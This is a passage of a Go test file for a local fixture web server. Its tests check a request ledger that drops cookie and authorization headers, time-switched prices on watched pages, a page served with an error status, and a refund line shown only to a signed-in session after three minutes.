			"accept": "text/html", "accept-language": "en-US,en;q=0.9",
			"x-requested-with": "XMLHttpRequest",
		} {
			if got := entry.Headers[name]; got != want {
				t.Errorf("%s: %s = %q, not %q", entry.Path, name, got, want)
			}
		}
		for _, never := range []string{"cookie", "authorization"} {
			if got, found := entry.Headers[never]; found {
				t.Errorf("%s: the ledger kept %s = %q", entry.Path, never, got)
			}
		}
	}
	if browser.cookie == nil {
		t.Fatal("the site handed out no session cookie")
	}

	fetcher := &visitor{site: site(t), ua: "curl/7.81.0"}
	fetcher.do(t, http.MethodGet, "/fixtures/sample-app/", nil)
	entry := fetcher.ledger(t).Requests.Entries[0]
	if len(entry.Headers) != 0 {
		t.Errorf("a text fetch was recorded with headers: %+v", entry.Headers)
	}
	if !strings.Contains(fetcher.do(t, http.MethodGet, "/ledger", nil).Body.String(), `"ua": "curl/7.81.0"`) {
		t.Error("the ledger does not say who asked")
	}
}

func TestATimedElementIsThereOnlyOnItsSideOfTheMoment(t *testing.T) {
	page := `<p data-before="5m">$240</p><p class="x" data-after="5m">$180</p>` +
		`<div data-after="bad">kept</div>`
	if got := timed(page, 4*time.Minute); got != `<p>$240</p><div data-after="bad">kept</div>` {
		t.Errorf("before the moment: %q", got)
	}
	if got := timed(page, 5*time.Minute); got != `<p class="x">$180</p><div data-after="bad">kept</div>` {
		t.Errorf("at the moment: %q", got)
	}
}

func TestTheWatchedPagesChangeThreeMinutesAfterTheLedgerIsReset(t *testing.T) {
	at := time.Date(2026, 9, 30, 12, 0, 0, 0, time.UTC)
	v := &visitor{site: New(filepath.Join(RepoRoot(), DefaultFixtures),
		func() time.Time { return at })}
	v.do(t, http.MethodPost, "/ledger/reset", nil)

	at = at.Add(2 * time.Minute)
	room := v.do(t, http.MethodGet, "/fixtures/room-watch/", nil).Body.String()
	sale := v.do(t, http.MethodGet, "/fixtures/sale-watch/", nil).Body.String()
	if !strings.Contains(room, "$240 per night") || strings.Contains(room, "$180") {
		t.Errorf("two minutes in, the room page reads:\n%s", room)
	}
	if !strings.Contains(sale, "$96") || strings.Contains(sale, "has ended") {
		t.Errorf("two minutes in, the sale page reads:\n%s", sale)
	}

	at = at.Add(time.Minute)
	room = v.do(t, http.MethodGet, "/fixtures/room-watch/", nil).Body.String()
	sale = v.do(t, http.MethodGet, "/fixtures/sale-watch/", nil).Body.String()
	if !strings.Contains(room, "$180 per night") || strings.Contains(room, "$240") {
		t.Errorf("three minutes in, the room page reads:\n%s", room)
	}
	if !strings.Contains(sale, "The autumn sale has ended.") || strings.Contains(sale, "$96") {
		t.Errorf("three minutes in, the sale page reads:\n%s", sale)
	}

	v.do(t, http.MethodPost, "/ledger/reset", nil)
	if room := v.do(t, http.MethodGet, "/fixtures/room-watch/", nil).Body.String(); !strings.Contains(room, "$240") {
		t.Errorf("a reset did not put the room back at $240:\n%s", room)
	}
}

func TestAFixtureWithAStatusIsServedWithIt(t *testing.T) {
	v := &visitor{site: site(t)}
	rec := v.do(t, http.MethodGet, "/fixtures/verdict-down/", nil)
	if rec.Code != http.StatusInternalServerError ||
		!strings.Contains(rec.Body.String(), "Internal Server Error") {
		t.Errorf("verdict-down answered %d:\n%s", rec.Code, rec.Body.String())
	}
	for page, want := range map[string]string{
		"p01.html": "$240 per night", "p02.html": "$180 per night", "p03.html": "$200 per night",
	} {
		rec := v.do(t, http.MethodGet, "/fixtures/verdict-watch/"+page, nil)
		if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), want) {
			t.Errorf("%s answered %d without %q", page, rec.Code, want)
		}
	}
	if code := v.do(t, http.MethodGet, "/fixtures/verdict-watch/p99.html", nil).Code; code !=
		http.StatusNotFound {
		t.Errorf("a page the fixture does not have answered %d", code)
	}
}

func TestTheRefundShowsOnlyToASignedInSessionAndOnlyThreeMinutesIn(t *testing.T) {
	at := time.Date(2026, 10, 18, 13, 0, 0, 0, time.UTC)
	v := &visitor{site: New(filepath.Join(RepoRoot(), DefaultFixtures),
		func() time.Time { return at })}
	v.do(t, http.MethodPost, "/ledger/reset", nil)

	for _, path := range []string{"/fixtures/refund-watch/", "/fixtures/refund-watch/?signedin=1"} {
		page := (&visitor{site: v.site}).do(t, http.MethodGet, path, nil).Body.String()
		if visible(page, "Recent activity") || visible(page, "42.10") {
			t.Errorf("%s shows the activity to a session that never signed in:\n%s", path, page)
		}
	}
	if page := v.do(t, http.MethodGet, "/fixtures/refund-watch/", nil).Body.String(); !visible(page,
		`action="/fixtures/refund-watch/login?signedin=1"`) {
		t.Fatalf("there is no sign-in on the page:\n%s", page)
	}

	at = at.Add(2 * time.Minute)
	signedIn := v.post(t, "/fixtures/refund-watch/login?signedin=1", url.Values{
		"email": {"tester@errata.example"}, "password": {"correct-horse-battery"},
	})
	if !visible(signedIn, "Harborline Air — fare, booking HL-7Q2K") ||
		visible(signedIn, "refund, booking") {
		t.Errorf("two minutes in, the signed-in page reads:\n%s", signedIn)
	}

	at = at.Add(time.Minute)
	later := v.do(t, http.MethodGet, "/fixtures/refund-watch/?signedin=1", nil).Body.String()
	if !visible(later, "Harborline Air — refund, booking HL-7Q2K") || !visible(later, "−$42.10") {
		t.Errorf("three minutes in, the signed-in page reads:\n%s", later)
	}
}
